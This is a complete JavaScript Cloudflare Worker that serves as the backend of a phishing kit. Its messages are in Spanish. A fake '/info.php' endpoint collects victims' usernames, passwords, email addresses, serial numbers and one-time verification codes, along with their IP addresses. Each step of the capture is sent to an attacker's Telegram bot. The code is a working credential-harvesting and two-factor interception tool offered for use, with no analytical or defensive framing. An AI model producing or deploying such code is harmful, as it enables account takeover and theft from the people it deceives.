const json = (o, st = 200) =>
  new Response(JSON.stringify(o), { status: st, headers: { 'Content-Type': 'application/json' } });

const esc = s => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

const LIMITE = 25;
const VENTANA = 600;

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === '/info.php') {
      if (request.method !== 'POST')
        return json({ success: false, ok: false, motivo: 'metodo' }, 405);
      return enviar(request, env);
    }

    return env.ASSETS.fetch(request);
  }
};

async function enviar(request, env) {
  if (parseInt(request.headers.get('Content-Length') || '0') > 10000)
    return json({ success: false, ok: false, motivo: 'grande' }, 413);

  const ct = request.headers.get('Content-Type') || '';
  let d = {};
  try {
    if (ct.includes('application/json')) d = await request.json();
    else d = Object.fromEntries(await request.formData());
  } catch {
    return json({ success: false, ok: false, motivo: 'formato' }, 400);
  }

  const ip = request.headers.get('CF-Connecting-IP')
          || (request.headers.get('X-Forwarded-For') || '').split(',')[0].trim()
          || 'IP no disponible';

  const ipEsc = esc(ip);
  const u = esc(String(d.username || '').slice(0, 200));
  const p = esc(String(d.password || '').slice(0, 200));
  const e = esc(String(d.email || '').slice(0, 200));
  const s = esc(String(d.serial || '').slice(0, 200));
  const c = esc(String(d.code || '').slice(0, 50));
  const fecha = new Date().toISOString();

  let msg = '';

  switch (d.step) {
    case 'page_visit':
      msg = `🚨 <b>NUEVA VISITA A PVS</b>\n\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_1_username':
      if (!d.username) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔐 <b>PVS - PASO 1: USUARIO</b>\n\n👤 <b>Usuario:</b> ${u}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_2_password':
      if (!d.username || !d.password) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔐 <b>PVS - PASO 2: CONTRASEÑA</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n📅 <b>Fecha:</b> ${fecha}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_3_verification':
      if (!d.username || !d.password) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔐 <b>PVS - PASO 3: VERIFICACIÓN</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_4_code_verification':
      if (!d.username || !d.password || !d.code) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔐 <b>PVS - PASO 4: CÓDIGO RECIBIDO</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n🔢 <b>Código:</b> ${c}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_4_new_code_sent':
      if (!d.username || !d.password) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔄 <b>PVS - CÓDIGO VENCIDO</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_3_complete_data':
      if (!d.username || !d.password || !d.email || !d.serial) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🔐 <b>PVS - PASO 3: DATOS COMPLETOS</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n📧 <b>Email:</b> ${e}\n🔢 <b>Serial:</b> ${s}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    case 'step_4_final_code':
      if (!d.username || !d.password || !d.email || !d.serial || !d.code) return json({ success: false, ok: false, motivo: 'vacio' }, 400);
      msg = `🎯 <b>PVS - INFORMACIÓN COMPLETA</b>\n\n👤 <b>Usuario:</b> ${u}\n🔑 <b>Contraseña:</b> ${p}\n📧 <b>Email:</b> ${e}\n🔢 <b>Serial:</b> ${s}\n🔐 <b>Código:</b> ${c}\n🌐 <b>IP:</b> ${ipEsc}`;
      break;

    default:
      return json({ success: false, ok: false, motivo: 'step' }, 400);
  }

  const k = 'rl:' + ip;
  const n = parseInt((await env.KV.get(k)) || '0');
  if (n >= LIMITE) return json({ success: false, ok: false, motivo: 'limite' }, 429);
  await env.KV.put(k, String(n + 1), { expirationTtl: VENTANA });

  const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: env.TG_CHAT,
      text: msg,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    })
  });

  return json({ success: true, ok: r.ok, step: d.step, timestamp: fecha }, r.ok ? 200 : 502);
}
